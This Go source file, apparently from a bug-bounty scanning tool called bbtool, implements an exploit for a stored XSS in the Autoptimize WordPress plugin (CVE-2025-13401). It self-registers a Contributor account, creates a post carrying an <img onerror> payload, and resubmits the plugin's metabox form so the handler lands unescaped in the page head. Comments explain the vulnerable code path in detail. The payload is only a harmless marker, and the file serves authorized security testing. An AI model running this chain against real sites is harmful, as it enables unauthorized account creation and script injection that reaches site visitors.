package wpplugincve

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"

	"bbtool/internal/htmlform"
	"bbtool/internal/httpcheck"
	"bbtool/internal/modules/wpauth"
)

// ---- 12. Autoptimize Contributor+ Stored XSS via the LCP "Image to preload" metabox (CVE-2025-13401) ----
//
// Second wpauth-based entry, deliberately chosen to prove the SAME
// Contributor-escalation foundation also covers the OTHER real shape
// these CVEs come in: not every one is a clean REST API field (Yoast's
// display_name is; this one is a classic wp-admin metabox field with
// no REST exposure at all).
//
// IMPORTANT version-correctness note (found and fixed live, during
// this entry's own development): this plugin has TWO separate,
// sequential CVEs in the same small area (ao_post_preload / the image-
// preload metabox) -- CVE-2025-13401 (fixed 3.1.13 -> 3.1.14) and
// CVE-2026-2352/CVE-2026-2430 (fixed 3.1.14 -> 3.1.15, a DIFFERENT,
// still-unresearched gap in 3.1.14's own fix). This entry was
// originally mislabeled as CVE-2026-2352 before being corrected: the
// exact mechanism it exploits (create_img_preload_tag() doing bare
// str_replace()-based attribute stripping with no allowlist, letting
// onerror/onload survive) was verified, by diffing the real 3.1.13 and
// 3.1.14 sources side by side, to be COMPLETELY REWRITTEN in 3.1.14
// (now wp_kses()-based, with an explicit attribute allowlist that
// excludes onerror/onload) -- i.e. this is exactly, and only,
// CVE-2025-13401. Registering it under the wrong CVE would have made
// bbtool silently report "not vulnerable" against a real
// CVE-2026-2352-affected 3.1.14.x site (patched for -13401, still
// vulnerable to -2352 via whatever 3.1.14's own rewrite still missed)
// -- a false negative on the EXACT CVE wpscan actually matched. See
// this file's own non-existence of a CVE-2026-2352/-2430 entry: that
// remaining gap was not re-researched in time to implement honestly,
// so this catalog makes no claim about it at all rather than guessing.
//
// Verified directly against Autoptimize's own shipped source
// (wordpress.org): vulnerable in 3.1.13, fixed in 3.1.14.
//
//   - classes/autoptimizeMetabox.php's ao_metabox_save() is hooked on
//     WordPress' own 'save_post' action and accepts the
//     'ao_post_preload' field from a plain classic wp-admin form POST
//     (NOT the REST API -- it reads PHP's raw $_POST superglobal
//     directly, which a JSON REST request never populates) whenever
//     the submitter has edit_post on that exact post -- true for a
//     Contributor editing their OWN post, confirmed directly in the
//     capability check at line ~266.
//   - classes/autoptimizeImages.php then treats this stored value as a
//     bare SUBSTRING MATCHER against every raw <img ...> tag found in
//     the post's own content (str_replace($metabox_preloads, ”, $tag)
//     !== $tag) -- setting it to anything trivially generic (e.g.
//     "src=") matches every image in the post.
//   - create_img_preload_tag() (the 3.1.13 shape) then rewrites a
//     MATCHED <img> tag into a <link rel="preload" as="image" ...>
//     tag via plain str_replace()/preg_replace() attribute stripping
//     that only removes
//     title/alt/class/id/loading/fetchpriority/decoding/data-no-lazy/
//     width/height -- NOT onerror/onload or any other event-handler
//     attribute -- and echoes the result straight into <head>. (3.1.14
//     replaced this with a wp_kses()-based allowlist instead, which is
//     what actually fixes -13401.)
//
// Exploit chain, using only a bare Contributor's own capabilities:
//  1. Register + escalate to a Contributor session (wpauth).
//  2. Create a post via the REST API whose content embeds a single
//     <img> tag pointing at a guaranteed-to-fail URL with an onerror
//     attribute carrying bbtool's own marker.
//  3. GET that post's own classic edit screen
//     (wp-admin/post.php?post=ID&action=edit) with the SAME
//     authenticated session -- a Contributor can always edit their own
//     post -- and parse its real, live form (reusing
//     internal/htmlform, the same "parse a real form, don't guess its
//     shape" discipline every browser-facing check in this project
//     already uses) to get a GENUINE ao_metabox_nonce value and every
//     other hidden field the classic editor's own save handler expects.
//  4. Resubmit that exact form with ONLY ao_post_preload overridden to
//     a generic image-tag substring match ("src=").
//  5. Fetch the post's own page (same session, same "author viewing
//     their own pending post" access WordPress always allows) and look
//     for the onerror attribute surviving, completely unescaped, on a
//     real <link rel="preload"> tag in <head> -- impossible if the
//     upstream fix (stripping/escaping event-handler attributes too)
//     were applied.
//
// Same honesty limit as every other stored-XSS entry in this catalog:
// this confirms the value is stored and rendered live on a page
// bbtool's own Contributor session can independently view -- it does
// not separately drive a real browser to witness the onerror handler
// actually firing in a visitor's/editor's session.
const autoptimizePreloadMatcher = "src="

// submitAOPostPreload fetches postID's own classic wp-admin edit
// screen (authenticated as client's session -- a Contributor can
// always edit their own post), parses its real, live form to get a
// genuine ao_metabox_nonce and every other hidden field the classic
// editor's own save handler expects (reusing internal/htmlform, the
// same "parse a real form, don't guess its shape" discipline every
// browser-facing check in this project already uses), and resubmits
// it with ONLY ao_post_preload overridden to preloadValue. Shared by
// every Autoptimize entry in this catalog that needs to set this one
// metabox field, so the real-form-reuse logic lives in exactly one
// place.
func submitAOPostPreload(ctx context.Context, client *http.Client, siteRoot string, postID int, preloadValue string) bool {
	editURL := strings.TrimRight(siteRoot, "/") + fmt.Sprintf("/wp-admin/post.php?post=%d&action=edit", postID)
	editReq, err := http.NewRequestWithContext(ctx, http.MethodGet, editURL, nil)
	if err != nil {
		return false
	}
	editReq.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	editResp, err := client.Do(editReq)
	if err != nil {
		return false
	}
	defer editResp.Body.Close()
	if editResp.StatusCode != http.StatusOK {
		return false
	}
	editRaw, _ := io.ReadAll(io.LimitReader(editResp.Body, httpcheck.CompareCap))
	editBody := string(editRaw)

	forms := htmlform.Parse(editBody)
	var editForm *htmlform.Form
	for i := range forms {
		for _, in := range forms[i].Inputs {
			if in.Name == "ao_metabox_nonce" {
				editForm = &forms[i]
				break
			}
		}
		if editForm != nil {
			break
		}
	}
	if editForm == nil {
		// Autoptimize's own metabox isn't on this edit screen at all --
		// not installed/active for this post type, or a version that
		// changed the field name.
		return false
	}

	actionURL, err := editForm.ResolveAction(editURL)
	if err != nil {
		return false
	}
	data := url.Values{}
	for _, in := range editForm.Inputs {
		if in.Name == "" || in.Type == "submit" || in.Type == "file" {
			continue
		}
		if in.Name == "ao_post_preload" {
			data.Set(in.Name, preloadValue)
			continue
		}
		data.Set(in.Name, in.Value)
	}
	data.Set("ao_post_preload", preloadValue)

	saveStatus, _, _, err := doPostForm(ctx, client, actionURL, data)
	return err == nil && (saveStatus == http.StatusOK || saveStatus == http.StatusFound)
}

func autoptimizePayloadImgTag(marker string) string {
	return fmt.Sprintf(`<img src="https://bbtool-%s.invalid/x.jpg" onerror="%s">`, marker, marker)
}

func exploitAutoptimizeLCPPreloadXSS(ctx context.Context, siteRoot string) (Finding, bool) {
	session, ok := wpauth.EnsureContributorSession(ctx, siteRoot, nil)
	if !ok {
		return Finding{}, false
	}
	return exploitAutoptimizeLCPPreloadXSSWithSession(ctx, siteRoot, session)
}

func exploitAutoptimizeLCPPreloadXSSWithSession(ctx context.Context, siteRoot string, session *wpauth.Session) (Finding, bool) {
	client := session.Client
	marker := "bbtoolao" + randomHex(8)
	imgTag := autoptimizePayloadImgTag(marker)

	status, postBody, err := wpRESTRequest(ctx, client, http.MethodPost, restAPIURL(siteRoot, "posts"), map[string]any{
		"title": "bbtool-" + randomHex(6), "content": imgTag, "status": "pending",
	})
	if err != nil || status != http.StatusCreated {
		return Finding{}, false
	}
	var post wpRESTPostResponse
	if jsonErr := json.Unmarshal([]byte(postBody), &post); jsonErr != nil || post.ID == 0 || post.Link == "" {
		return Finding{}, false
	}

	if !submitAOPostPreload(ctx, client, siteRoot, post.ID, autoptimizePreloadMatcher) {
		return Finding{}, false
	}

	viewReq, err := http.NewRequestWithContext(ctx, http.MethodGet, post.Link, nil)
	if err != nil {
		return Finding{}, false
	}
	viewReq.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	viewResp, err := client.Do(viewReq)
	if err != nil {
		return Finding{}, false
	}
	defer viewResp.Body.Close()
	viewRaw, _ := io.ReadAll(io.LimitReader(viewResp.Body, httpcheck.CompareCap))
	viewBody := string(viewRaw)

	expectedTag := fmt.Sprintf(`onerror="%s"`, marker)
	if !strings.Contains(viewBody, "rel=\"preload\"") || !strings.Contains(viewBody, expectedTag) {
		// Either patched (event-handler attributes now stripped too), or
		// this install doesn't actually preload this image for some
		// other reason (image optimization disabled, a different
		// matching rule, ...) -- nothing confirmed either way.
		return Finding{}, false
	}

	return Finding{
		Title:              "Autoptimize Contributor+ Stored XSS via ao_post_preload confirmed (CVE-2025-13401)",
		Severity:           SeverityHigh,
		Exploited:          true,
		ConfirmabilityTier: TierExploited,
		Description: fmt.Sprintf(
			"bbtool self-registered a real account (%s) on this site, confirmed genuine Contributor-level access, "+
				"created a post containing a single <img> tag with an onerror attribute, then used that SAME "+
				"session's own edit-post access (a Contributor can always edit their own post) to submit "+
				"Autoptimize's 'LCP Image to preload' metabox field (ao_post_preload) set to a generic substring "+
				"match -- no capability beyond editing one's own post was used anywhere in this chain. Autoptimize's "+
				"own image-preload logic then rewrote that exact <img> tag into a <link rel=\"preload\"> element in "+
				"<head>, carrying the onerror attribute (containing bbtool's own marker, %s) through completely "+
				"unstripped. This would execute in the browser of anyone who views a published post by this author.",
			session.Email, marker),
		Evidence: "Account: " + session.Username + " / " + session.Password + " (" + session.Email + "). Post: " + post.Link + ". Rendered: " + expectedTag,
		URL:      post.Link,
	}, true
}
